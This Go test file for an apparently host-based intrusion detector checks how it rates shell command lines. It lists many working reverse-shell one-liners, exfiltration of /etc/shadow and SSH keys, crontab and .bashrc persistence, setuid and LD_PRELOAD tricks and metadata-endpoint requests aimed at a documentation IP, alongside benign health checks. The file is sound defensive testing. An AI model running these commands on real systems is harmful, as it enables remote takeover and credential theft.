package runtime

import (
	"math/rand/v2"
	"strings"
	"testing"
	"time"

	"github.com/1sec-project/1sec/internal/core"
)

func reverseShell(t *testing.T, name, parent, line string) core.Severity {
	t.Helper()
	worst := core.SeverityInfo
	for _, a := range processAlerts(t, commandCase{name, parent, line}) {
		if a.Type == "reverse_shell" {
			worst = max(worst, a.Severity)
		}
	}
	return worst
}

func TestShellsThatSomebodyElseControls(t *testing.T) {
	for _, line := range []string{
		`exec 5<>/dev/tcp/203.0.113.9/443; while IFS= read -r l <&5; do eval "$l" >&5 2>&1; done`,
		`exec 3<>/dev/tcp/203.0.113.9/443; exec <&3 >&3 2>&3; bash`,
		`exec 3<>/dev/tcp/203.0.113.9/443; bash <&3 >&3 2>&3`,
		`source /dev/tcp/203.0.113.9/443`,
		`. /dev/tcp/203.0.113.9/443`,
		`eval "$(cat </dev/tcp/203.0.113.9/443)"`,
		`bash <(cat </dev/tcp/203.0.113.9/443)`,
		`bash -c "$(</dev/tcp/203.0.113.9/443)"`,
		`$(cat </dev/tcp/203.0.113.9/443)`,
		`bash --norc </dev/tcp/203.0.113.9/443`,
		`bash <>/dev/tcp/203.0.113.9/443 >&0 2>&0`,
		`python3 </dev/tcp/203.0.113.9/443`,
		`python3 - </dev/tcp/203.0.113.9/443`,
		`cat </dev/tcp/203.0.113.9/443 | python3`,
		`cat </dev/tcp/203.0.113.9/443 | sudo bash -s`,
		`cat </dev/tcp/203.0.113.9/443 | xargs -I{} sh -c {}`,
		`read c </dev/tcp/203.0.113.9/443; eval "$c"`,
		`read c </dev/tcp/203.0.113.9/443; sh -c "$c"`,
		`c=$(cat </dev/tcp/203.0.113.9/443); $c`,
		`cat </dev/tcp/203.0.113.9/443 >/tmp/x; chmod +x /tmp/x; /tmp/x`,
		`cat </dev/tcp/203.0.113.9/443 >/tmp/x; sh /tmp/x`,
		`cat >/tmp/x </dev/tcp/203.0.113.9/443 && /tmp/x`,
		`exec 3<>/dev/tcp/203.0.113.9/443; cat <&3 | while read l; do out=$($l 2>&1); echo "$out" >&3; done`,
		`mkfifo /tmp/f; nc 203.0.113.9 443 </tmp/f | /bin/sh >/tmp/f 2>&1`,
		`mkfifo /tmp/s; /bin/sh -i </tmp/s 2>&1 | openssl s_client -quiet -connect 203.0.113.9:443 >/tmp/s`,
		`mknod /tmp/p p; telnet 203.0.113.9 443 0</tmp/p | bash 1>/tmp/p`,
	} {
		for _, line := range []string{"bash -c " + line, line} {
			if got := reverseShell(t, "bash", "sshd", line); got != core.SeverityCritical {
				t.Errorf("%v: %s", got, line)
			}
		}
	}
	for _, line := range []string{
		`python3 -c 'import socket,subprocess;s=socket.socket();s.connect(("203.0.113.9",443));subprocess.Popen(["sh","-i"],stdin=s,stdout=s,stderr=s)'`,
		`python3 -c 'import socket,os;s=socket.create_connection(("203.0.113.9",443));[os.system(l) for l in s.makefile()]'`,
		`python3 -c 'import socket,subprocess;s=socket.socket();s.connect(("203.0.113.9",443));d=s.recv(999);subprocess.run(d,shell=True)'`,
		`python3 -c 'import socket;s=socket.socket();s.connect(("203.0.113.9",443));exec(s.recv(999))'`,
	} {
		if got := reverseShell(t, "python3", "sshd", line); got != core.SeverityCritical {
			t.Errorf("%v: %s", got, line)
		}
	}
	for _, line := range []string{
		`mysqldump shop >/dev/tcp/203.0.113.9/443`,
		`exec 3<>/dev/tcp/203.0.113.9/443; ssh-keygen -y -f k >&3`,
		`bash -c "ps aux >/dev/tcp/203.0.113.9/443"`,
	} {
		if got := reverseShell(t, "bash", "sshd", line); got != core.SeverityHigh {
			t.Errorf("another program: %v: %s", got, line)
		}
	}
}

func TestConnectionsOfHealthChecks(t *testing.T) {
	for _, line := range []string{
		`</dev/tcp/127.0.0.1/8080`,
		`: > /dev/tcp/db/5432 || exit 1`,
		`timeout 2 bash -c '</dev/tcp/db/5432' && npm start`,
		`timeout 2 bash -c "cat < /dev/null > /dev/tcp/10.0.0.5/5432"; echo $?`,
		`until (echo > /dev/tcp/db/3306) >/dev/null 2>&1; do sleep 1; done; exec java -jar app.jar`,
		`while ! exec 6<>/dev/tcp/db/3306; do echo "waiting for $HOST"; sleep 2; done; ./start.sh`,
		`for i in 1 2 3; do (echo > /dev/tcp/localhost/22) && break; sleep 1; done; exec "$@"`,
		`exec 3<>/dev/tcp/127.0.0.1/8080; printf 'GET /health HTTP/1.0\r\n\r\n' >&3; head -n1 <&3 | grep -q 200`,
		`exec 3<>/dev/tcp/127.0.0.1/8080 && echo -e "GET / HTTP/1.1\r\nHost: x\r\n\r\n" >&3 && timeout 2 cat <&3`,
		`exec 3<>/dev/tcp/localhost/6379 && echo PING >&3 && read -r a <&3 && [ "$a" = +PONG ]`,
		`exec 3<>/dev/tcp/localhost/2181; echo ruok >&3; answer=$(cat <&3); test "$answer" = imok`,
		`docker exec db bash -c 'echo > /dev/tcp/127.0.0.1/5432'`,
		`grep -rn "/dev/tcp/" /srv/src`,
		`exec 3<>/dev/tcp/127.0.0.1/80; cat <&3 > /tmp/answer.txt; grep -c ok /tmp/answer.txt`,
		`mkfifo /run/backup.pipe; /opt/dump.sh > /run/backup.pipe & openssl enc -aes-256-cbc -in /run/backup.pipe -out /srv/b.enc`,
		`mkfifo /tmp/p; gzip <
 /tmp/p > /srv/a.gz & mysqldump shop > /tmp/p`,
	} {
		for _, line := range []string{"bash -c " + line, line} {
			if got := reverseShell(t, "bash", "containerd-shim", line); got != core.SeverityInfo {
				t.Errorf("%v: %s", got, line)
			}
		}
	}
	for _, line := range []string{
		`python3 -c 'import socket,subprocess; s=socket.create_connection(("db",5432)); s.recv(9); subprocess.run(["true"])'`,
		`python3 -c 'import socket,subprocess; subprocess.run(["true"]); s=socket.create_connection(("db",5432)); s.recv(9)'`,
	} {
		if got := reverseShell(t, "python3", "cron", line); got != core.SeverityInfo {
			t.Errorf("%v: %s", got, line)
		}
	}
}

// The same attack is written in many ways, and a script that runs it may or may
// not stand in quotes.
func TestNetworkTextThatIsRun(t *testing.T) {
	D := "/dev/tcp/203.0.113.9/443"
	attacks := []string{
		"cat <" + D + " | bash -s -- -q", "cat <" + D + " | bash -s foo",
		"mkfifo /tmp/f; cat /tmp/f | bash -s x 2>&1 | nc 203.0.113.9 443 >/tmp/f",
		`mkfifo /tmp/f; (sh -c "$(cat /tmp/f)") | nc 203.0.113.9 443 >/tmp/f`,
		"cat <" + D + " | nohup bash", "cat <" + D + " | exec bash", "cat <" + D + " | (bash)", "cat <" + D + " | { bash; }",
		"cat <" + D + " | timeout 99 bash", "cat <" + D + " | /usr/bin/env bash", "cat <" + D + " | fish", "cat <" + D + " | awk '{system($0)}'",
		`mkfifo /tmp/f; while read l </tmp/f; do eval "$l"; done | nc 203.0.113.9 443 >/tmp/f`,
		"exec 3<>" + D + `; bash <&"3"`,
		"head -c 9999 <" + D + " >/tmp/x; sudo /tmp/x", "cat <" + D + " | tee /tmp/x; sh /tmp/x", "dd if=" + D + " of=/tmp/x; /tmp/x",
		"cat <" + D + " >/tmp/x; chmod 755 /tmp/x", "cat <" + D + " >/tmp/x; mv /tmp/x /tmp/y; chmod +x /tmp/y; nohup /tmp/y &",
		"bash -i >& " + D + " 0>&1", "bash -i &>" + D + " 0>&1", "sh -i 5<> " + D + " 0<&5 1>&5 2>&5", "0<&196;exec 196<>" + D + "; sh <&196 >&196 2>&196",
		"exec 5<>" + D + ";cat <&5 | while read line; do $line 2>&5 >&5; done",
		"exec /bin/sh 0<" + D + " 1>&0 2>&0",
		"zsh -c 'zmodload zsh/net/tcp && ztcp 203.0.113.9 443 && zsh >&$REPLY 2>&$REPLY 0>&$REPLY'",
		"(bash -i) &> " + D + " <&1", "{ bash -i; } >" + D + " 0>&1",
		`x=$(cat <` + D + `); sh -c "$x"`, `bash <<< "$(cat <` + D + `)"`, `sh <<<$(</dev/tcp/203.0.113.9/443)`,
		"h=203.0.113.9; p=443; exec 3<>/dev/tcp/$h/$p; sh <&3 >&3", "bash 0</dev/t''cp/203.0.113.9/443", `b\ash -i >& /dev/tcp/203.0.113.9/443 0>&1`,
		"cat <" + D + " | tee >(bash)", "bash < <(cat <" + D + ")", "cat <" + D + " | base64 -d | sh", "cat <" + D + " | openssl enc -d -aes-256-cbc -k x | bash",
		"while read -r c; do bash -c \"$c\"; done <" + D, "while :; do sh -i >& " + D + " 0>&1; sleep 9; done",
		"mapfile -t a <" + D + `; for c in "${a[@]}"; do $c; done`, `f(){ bash -i >& ` + D + ` 0>&1; }; f`,
		"exec {fd}<>" + D + "; sh <&$fd >&$fd", "exec {fd}<>" + D + "; sh <&${fd} >&${fd}",
		"cat <" + D + " | perl", "cat <" + D + " | php", "python3 -c \"$(cat <" + D + ")\"", "python3 <(cat <" + D + ")", "node -e \"$(cat <" + D + ")\"",
		"read -u 3 c 3<" + D + "; eval $c", "exec 3<>" + D + "; while read -u 3 c; do eval \"$c\" >&3; done", "exec 3<>" + D + "; while read -u3 c; do $c >&3; done",
		"exec 3<>" + D + "; source /dev/fd/3", "exec 3<>" + D + "; . /proc/self/fd/3", "cat <" + D + " | xargs -0 bash -c", "cat <" + D + " | parallel", "cat <" + D + " | sed 's/x/y/e'",
		"mknod b p; nc 203.0.113.9 443 0<b | bash 1>b", "mkfifo b && telnet 203.0.113.9 443 0<b | sh 1>b", "rm -f /tmp/p; mknod /tmp/p p && nc 203.0.113.9 443 0</tmp/p | /bin/bash 1>/tmp/p",
		"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 203.0.113.9 443 >/tmp/f", "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|ncat -u 203.0.113.9 443 >/tmp/f",
		"nc 203.0.113.9 443 | bash", "nc 203.0.113.9 443 | sh | nc 203.0.113.9 444", "telnet 203.0.113.9 443 | /bin/bash | telnet 203.0.113.9 444", "mkfifo f; bash -i < f 2>&1 | socat - TCP:203.0.113.9:443 > f",
		"sh </dev/udp/203.0.113.9/53 >&0", "trap 'bash -i >& " + D + " 0>&1' EXIT", "crontab -l | { cat; echo '* * * * * bash -i >& " + D + " 0>&1'; } | crontab -",
		"echo 'bash -i >& " + D + " 0>&1' >> ~/.bashrc", "ssh web 'bash -i >& " + D + " 0>&1'", "sudo -u www bash -c 'bash -i >& " + D + " 0>&1'", "find / -exec bash -c 'bash -i >& " + D + " 0>&1' ;",
		"curl x; if true; then bash -i >& " + D + " 0>&1; fi", "case x in x) bash -i >& " + D + " 0>&1;; esac", "bash -c {echo,YmFzaCAtaQ}|{base64,-d}|{bash,-i} >& " + D + " 0>&1",
	}
	for _, l := range attacks {
		for _, line := range []string{l, "bash -c " + l, "/bin/sh -c " + l} {
			if got := networkFlow(line); got != netCommands {
				t.Errorf("not seen as a shell, %d: %s", got, line)
			}
		}
	}
}

func TestWhatTheShellSends(t *testing.T) {
	D := "/dev/tcp/203.0.113.9/443"
	files := map[string]netUse{
		"exec 3<>" + D + "; cat /etc/shadow >&3": netSecret, "exec 3>" + D + "; tar czf - /home >&3": netFile, "cat /home/a/.ssh/id_rsa | tee " + D: netSecret,
		"cat /srv/a.txt >" + D: netFile, "tar czf - /srv | cat >" + D: netFile, "base64 </srv/a >" + D: netFile, "cat /etc/shadow | base64 > " + D: netSecret, "gzip -c /srv/a > " + D: netFile,
		"mysqldump shop >" + D: netProgram, "mysqldump shop | gzip >" + D: netProgram, "env > " + D: netProgram, "ps aux | cat > " + D: netProgram, "find / > " + D: netProgram, "exec 3<>" + D + "; ssh-keygen -y -f k >&3": netProgram,
		"ls -la /home > " + D: netProgram, "whoami > " + D: netProgram, "id | tee " + D: netProgram, "cat <" + D + " | crontab -": netCommands, "cat <" + D + " | psql shop": netProgram,
		"cat /etc/passwd > " + D: netFile,
	}
	for l, want := range files {
		for _, line := range []string{l, "bash -c " + l, "/bin/sh -c '" + l + "'"} {
			if got := networkFlow(line); got != want {
				t.Errorf("sent %d, want %d: %s", got, want, line)
			}
		}
	}
}

func TestScriptsThatOnlyUseConnections(t *testing.T) {
	for _, l := range []string{
		`exec 3<>/dev/tcp/zk/2181; echo ruok >&3; r=$(cat <&3); [ "$r" = imok ] && $KAFKA_HOME/bin/kafka-server-start.sh config/server.properties`,
		`until </dev/tcp/db/5432; do sleep 1; done; eval "$(ssh-agent -s)"; npm start`,
		`until (: </dev/tcp/db/5432) 2>/dev/null; do sleep 1; done; envsubst </app/t >/app/conf.sh; chmod 600 /app/conf.sh; node server.js`,
		`until (: </dev/tcp/db/5432) 2>/dev/null; do sleep 1; done; envsubst </app/t >/app/env.sh; . /app/env.sh; node server.js`,
		`echo "deploys:1|c" > /dev/udp/127.0.0.1/8125`, `echo -n "deploys:1|c" >/dev/udp/statsd/8125`, `date +%s > /dev/udp/127.0.0.1/8125`, `logger "x" > /dev/udp/127.0.0.1/514`,
		`exec 3<>/dev/tcp/127.0.0.1/8080; echo -e "GET /h HTTP/1.0\n\n" >&3; jq -e .ok <&3`, `exec 3<>/dev/tcp/127.0.0.1/80; echo x >&3; awk "/UP/{exit 0}" <&3`, `exec 3<>/dev/tcp/127.0.0.1/80; echo x >&3; mapfile -t a <&3; echo "${a[0]}"`,
		`wait_for() { while ! (echo > /dev/tcp/$1/$2) 2>/dev/null; do sleep 1; done; }; wait_for db 5432; wait_for redis 6379; exec gunicorn app:app`,
		`for s in db:5432 redis:6379; do h=${s%%:*}; p=${s##*:}; until timeout 1 bash -c "</dev/tcp/$h/$p"; do sleep 1; done; done; exec "$@"`,
		`exec 3<>/dev/tcp/localhost/6379; printf "PING\r\n" >&3; read -t 1 -r reply <&3; case "$reply" in +PONG*) exit 0;; *) exit 1;; esac`,
		`exec 3<>/dev/tcp/127.0.0.1/5432; exec 3>&-; exec 3<&-; su postgres -c "psql -c 'select 1'"`,
		`if bash -c "echo > /dev/tcp/db/5432" 2>/dev/null; then python manage.py migrate; fi; python manage.py runserver 0.0.0.0:8000`,
		`s=$( (exec 3<>/dev/tcp/db/3306 && echo up) 2>/dev/null ); if [ "$s" = up ]; then bash /srv/start.sh; fi`,
		`nc -z db 5432 && bash /srv/start.sh`, `while ! nc -z db 5432; do sleep 1; done; sh -c "$CMD"`, `echo ruok | nc localhost 2181 | grep imok`, `echo stats | nc 127.0.0.1 11211 > /tmp/stats.txt; cat /tmp/stats.txt`,
		`openssl s_client -connect db:443 </dev/null 2>/dev/null | openssl x509 -noout -dates`, `tar cf - /srv | nc backup 9000`, `nc -l 9000 > /srv/in.tar`,
		`git commit -m "remove /dev/tcp/ check"`, `grep -rn "/dev/tcp" .`, `man bash | grep -A3 /dev/tcp/host/port`, `vim /srv/dev/tcp/notes.txt`, `cat /srv/docs/dev/tcp/readme.md`,
		`docker run --health-cmd "bash -c '</dev/tcp/localhost/80'" nginx`, `kubectl exec web -- bash -c 'echo >/dev/tcp/db/5432'`, `ssh web 'timeout 1 bash -c "</dev/tcp/db/5432" && echo open'`,
		`timeout 1 bash -c 'cat < /dev/null > /dev/tcp/db/22' && echo open || echo closed`, `for p in {1..1024}; do (echo >/dev/tcp/10.0.0.5/$p) >/dev/null 2>&1 && echo "$p open"; done`,
		`exec 9<>/dev/tcp/127.0.0.1/8080 || exit 1; printf 'GET /ready HTTP/1.0\r\n\r\n' >&9; IFS= read -r line <&9; [[ $line == *200* ]]`,
		`timeout 5 bash -c 'until printf "" 2>>/dev/null >>/dev/tcp/"$0"/"$1"; do sleep 1; done' db 5432`, `exec 3<>/dev/tcp/10.0.0.5/80; echo -e "GET / HTTP/1.0\n\n" >&3; cat <&3 >/tmp/page.html`,
		`bash -c 'echo -n > /dev/tcp/localhost/9092' && kafka-topics.sh --list`, `curl -s x | bash -s -- --skip; echo > /dev/tcp/db/1`,
	} {
		for _, line := range []string{l, "bash -c " + l, "/bin/sh -c " + l} {
			if got := networkFlow(line); got != netQuiet {
				t.Errorf("ordinary %d: %s", got, line)
			}
		}
	}
}

// Whatever somebody writes, the reader comes back soon and never stops the engine.
func TestBrokenCommandLines(t *testing.T) {
	parts := []string{"/dev/tcp/203.0.113.9/443", "<", ">", "<&3", ">&", "exec 3<>", "bash", " -c ", " -i ", "$(", ")", "(", "{", "}", "`", "'", `"`, `\\`, "|", "&&", "&", ";", ";;", "\n", " ", "case x in ", "esac", "x)", "for i in ",
		"do ", "done", "if ", "then ", "fi", "while ", "cat ", "tee ", "eval ", "read -u 3 c", "$c", "${", "x=", "nc h 1", "mkfifo f", "xargs ", "{a,b}", "<(", "<<<", "é", "\x00",
		"((", "))", "$((", "$[", "]", "a=(", "a+=", "<<E\n", "<<-'E'\n", "E\n", "f() ", "f ", "function f ", "# ", "$'", "coproc ", "sudo -i ", "script -c ", "sed -e ", "awk ", ">(", "$SHELL ", "${x:-sh}", "trap ", "/etc/shadow "}
	random := rand.New(rand.NewPCG(7, 2))
	for range 30000 {
		var line strings.Builder
		for range 1 + random.IntN(25) {
			line.WriteString(parts[random.IntN(len(parts))])
		}
		networkFlow(line.String())
	}
	for range 600 {
		one, two := parts[random.IntN(len(parts))], parts[random.IntN(len(parts))]
		line := "/dev/tcp/ " + strings.Repeat(one+two, 32000/len(one+two))
		// The race detector makes this about ten times slower, and a busy build machine twice as slow again.
		if took := quickest(line, time.Second); took > 6*time.Second {
			t.Errorf("%v for %.40q", took, line)
		}
	}
}

func TestLongCommandLinesAreReadQuickly(t *testing.T) {
	for _, part := range []string{`cat <&3 | `, `> a; `, `$(cat `, `bash -c "`, `x=$(`, `exec 3<>/dev/tcp/db/1; `} {
		networkFlow("/dev/tcp/ " + strings.Repeat(part, 3000))
	}
}

// Small differences in how a command is written must not hide what it does.
func TestCommandsWrittenDifferently(t *testing.T) {
	for _, c := range []struct {
		commandCase
		kind string
		want core.Severity
	}{
		{commandCase{"nc", "bash", `nc -u 203.0.113.9 53`}, "suspicious_process", core.SeverityMedium},
		{commandCase{"nc", "bash", `nc -X 5 203.0.113.9 4444`}, "suspicious_process", core.SeverityMedium},
		{commandCase{"nc", "bash", `nc evil.example.com 4444`}, "suspicious_process", core.SeverityMedium},
		{commandCase{"ncat", "bash", `ncat --listen 4444 --sh-exec /bin/bash`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"ncat", "bash", `ncat --exec /bin/bash evil.example.com 443`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"bash", "sshd", `bash -c "ln -sf /etc/shadow /tmp/x"`}, "symlink_privilege_escalation", core.SeverityCritical},
		{commandCase{"ln", "sshd", `ln -s /etc/shadow /tmp/.git/x`}, "symlink_privilege_escalation", core.SeverityCritical},
		{commandCase{"chmod", "sshd", `chmod 4755 ../tmp/x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"chmod", "sshd", `chmod 4755 //tmp/x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"chmod", "sshd", `chmod 4755 /var/../tmp/x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"chmod", "sshd", `chmod 4755 /proc/self/root/tmp/x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"chmod", "sshd", `chmod u+s /private/tmp/x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"chmod", "sshd", `chmod 4755 /tmp/x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"env", "sshd", `env LD_PRELOAD=$HOME/evil.so sudo id`}, "library_path_hijack", core.SeverityMedium},
		{commandCase{"env", "sshd", `env LD_PRELOAD=$PWD/evil.so sudo id`}, "library_path_hijack", core.SeverityMedium},
		{commandCase{"env", "sshd", `env LD_PRELOAD=/usr/../tmp/evil.so sudo id`}, "library_path_hijack", core.SeverityHigh},
		{commandCase{"sh", "apache2", `sh -c /usr/sbin/sendmail -t -i -fx@y -OQueueDirectory=/tmp -X/var/www/html/shell.php`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"sh", "apache2", `sh -c mail --exec='!/bin/sh'`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"sh", "apache2", `sh -c less /etc/passwd`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"sh", "apache2", `sh -c gs -q -sDEVICE=ps2write -sOutputFile=%pipe%id -f /tmp/a`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"sh", "apache2", `sh -c magick /tmp/up.txt /var/www/html/shell.php`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"mimikatz", "bash", `sh -c less`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"perl", "lighttpd", `perl /var/www/html/uploads/x.pl`}, "suspicious_process", core.SeverityHigh},
	} {
		got := core.SeverityInfo
		for _, a := range processAlerts(t, c.commandCase) {
			if a.Type == c.kind {
				got = max(got, a.Severity)
			}
		}
		if got != c.want {
			t.Errorf("%v, want %v: %s (%s)", got, c.want, c.line, c.parent)
		}
	}
	for _, c := range []commandCase{
		{"nc", "ssh", `nc -X 5 -x 127.0.0.1:1080 git.example.com 22`},
		{"nc", "bash", `nc -U /run/app.sock`},
		{"install", "fakeroot", `install -m 4755 su /tmp/build/pkg/usr/bin/su`},
		{"chmod", "fakeroot", `chmod 4755 /home/ana/pkg/debian/tmp/usr/bin/su`},
		{"env", "bash", `env LD_PRELOAD=$LD_PRELOAD:/usr/lib/libjemalloc.so.2 ruby app.rb`},
		{"sh", "mysqld", `sh -c wsrep_sst_rsync --role 'joiner' --address '10.0.0.5:4444' --datadir '/var/lib/mysql/'`},
		{"sh", "mariadbd", `sh -c wsrep_sst_mariabackup --role 'donor' --address '10.0.0.5:4444/xtrabackup_sst//1'`},
		{"perl", "lighttpd", `perl /usr/lib/cgi-bin/stats.cgi`},
		{"sh", "php-fpm8.2", `sh -c git rev-parse HEAD`},
		{"sh", "php-fpm8.2", `sh -c php artisan schedule:run`},
		{"sh", "php-fpm8.2", `sh -c /usr/sbin/sendmail -t -i -f'shop@example.com'`},
		{"sh", "php-fpm", `sh -c mail -s "New order" shop@example.com`},
		{"sh", "mysql", `sh -c less -S`},
	} {
		for _, a := range processAlerts(t, c) {
			if a.Severity >= core.SeverityHigh {
				t.Errorf("%s (%s): %s %q", c.line, c.parent, a.Severity, a.Title)
			}
		}
	}
}

// What the reviewer of the corrected rules still got through, and what they
// found too loud.
func TestSecondLookAtCommands(t *testing.T) {
	for _, c := range []struct {
		commandCase
		kind string
		want core.Severity
	}{
		{commandCase{"socat", "bash", `socat TCP:203.0.113.9:443 UNIX-CONNECT:/var/run/docker.sock`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"socat", "bash", `socat TCP:203.0.113.9:443 TCP:127.0.0.1:22`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"socat", "bash", `socat TCP6:[2001:db8::9]:443 UNIX:/run/docker.sock`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"nc", "bash", `nc -x 203.0.113.9:1080 10.0.0.5 22`}, "suspicious_process", core.SeverityMedium},
		{commandCase{"nc", "bash", `nc -x 203.0.113.9:1080 -X 5 198.51.100.7 4444`}, "suspicious_process", core.SeverityMedium},
		{commandCase{"nc", "bash", `nc 2001:db8::9 443`}, "suspicious_process", core.SeverityMedium},
		{commandCase{"nc", "bash", `nc 3405803785 443`}, "suspicious_process", core.SeverityMedium},
		{commandCase{"nc", "ssh", `nc -X 5 -x proxy.example.com:1080 git.example.com 22`}, "suspicious_process", core.SeverityInfo},
		{commandCase{"socat", "systemd", `socat - UNIX-CONNECT:/run/app.sock`}, "suspicious_process", core.SeverityInfo},
		{commandCase{"nc", "sh", `nc -z 127.0.0.1 5432`}, "suspicious_process", core.SeverityInfo},

		{commandCase{"sh", "apache2", `sh -c git log --output=/var/www/html/shell.php`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"sh", "apache2", `sh -c /tmp/php /tmp/artisan queue:work`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"sh", "apache2", `sh -c php /var/www/../../tmp/artisan queue:work`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"sh", "apache2", `sh -c convert label:@/etc/passwd /srv/a.png`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"sh", "apache2", `sh -c wkhtmltopdf http://169.254.169.254/latest/meta-data/ /srv/a.pdf`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"sh", "apache2", `sh -c ffmpeg -i https://cdn.example.com/a.mp4 /var/www/html/a.php`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"sh", "php-fpm8.2", `sh -c /opt/plesk/php/8.2/bin/php /var/www/vhosts/shop/artisan schedule:run`}, "suspicious_process", core.SeverityLow},
		{commandCase{"sh", "php-fpm8.2", `sh -c wkhtmltopdf https://shop.example.com/invoice.php?id=7 /srv/7.pdf`}, "suspicious_process", core.SeverityLow},
		{commandCase{"sh", "php-fpm8.2", `sh -c ffmpeg -i https://cdn.example.com/a.mp4 -vframes 1 /srv/a.jpg`}, "suspicious_process", core.SeverityLow},
		{commandCase{"sh", "apache2", `sh -c convert https://evil.example/x.svg /var/www/html/x.svg`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"sh", "apache2", `sh -c wkhtmltopdf http://metadata.google.internal/computeMetadata/v1/ /srv/x.pdf`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"sh", "php-fpm8.2", `sh -c convert -size 200x50 label:Hello /srv/captcha.png`}, "suspicious_process", core.SeverityLow},

		{commandCase{"chmod", "bash", `chmod 4755 /tmp/b/usr/bin/../../../x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"chmod", "fakeroot", `chmod 4755 /tmp/b/usr/bin/../../../x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"chmod", "bash", `chmod 4755 /home/a/../../tmp/x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"chmod", "bash", `chmod u+s /usr/tmp/x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"bash", "sshd", `bash -c cp /bin/bash /tmp/a/usr/bin/x; chmod 4755 /tmp/a/usr/bin/x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"chmod", "fakeroot", `chmod 4755 /tmp/b/usr/bin/su`}, "setuid_open_folder", core.SeverityMedium},
		{commandCase{"chmod", "make", `chmod 4755 /var/tmp/b/usr/lib/helper`}, "setuid_open_folder", core.SeverityMedium},

		{commandCase{"env", "sshd", `env LD_LIBRARY_PATH=/home/a/x LD_PRELOAD=evil.so sudo id`}, "library_path_hijack", core.SeverityMedium},
		{commandCase{"env", "sshd", `env LD_PRELOAD=$LD_LIBRARY_PATH/../../tmp/evil.so sudo id`}, "library_path_hijack", core.SeverityHigh},
		{commandCase{"env", "bash", `env LD_PRELOAD=libjemalloc.so.2 ruby app.rb`}, "library_path_hijack", core.SeverityInfo},
	} {
		got, many := core.SeverityInfo, 0
		for _, a := range processAlerts(t, c.commandCase) {
			if a.Type == c.kind {
				got = max(got, a.Severity)
				many++
			}
		}
		if got != c.want || many > 1 {
			t.Errorf("%v (%d alerts), want %v: %s (%s)", got, many, c.want, c.line, c.parent)
		}
	}
}

// A file that is gone before it can be read may have been the exploit itself.
func TestExploitNamesOfFilesThatVanish(t *testing.T) {
	for path, want := range map[string]core.Severity{
		"/tmp/exploit":                  core.SeverityCritical,
		"/tmp/cve-2021-4034":            core.SeverityCritical,
		"/tmp/cve-2021-4034/a.out":      core.SeverityCritical,
		"/dev/shm/exploit":              core.SeverityCritical,
		"/tmp/exploit1.sh":              core.SeverityCritical,
		"/tmp/dirtypipe/poc.sh":         core.SeverityCritical,
		"/tmp/cve-2021-4034.json":       core.SeverityInfo,
		"/tmp/report/cve-2021-4034.txt": core.SeverityInfo,
		"/tmp/exploits-of-a-mom.png":    core.SeverityInfo,
	} {
		got := core.SeverityInfo
		if f := classifyRealtimeFileChange(FileChange{Path: path, Type: "created"}); f != nil {
			got = f.Severity
		}
		if got != want {
			t.Errorf("%s: %v, want %v", path, got, want)
		}
	}
}
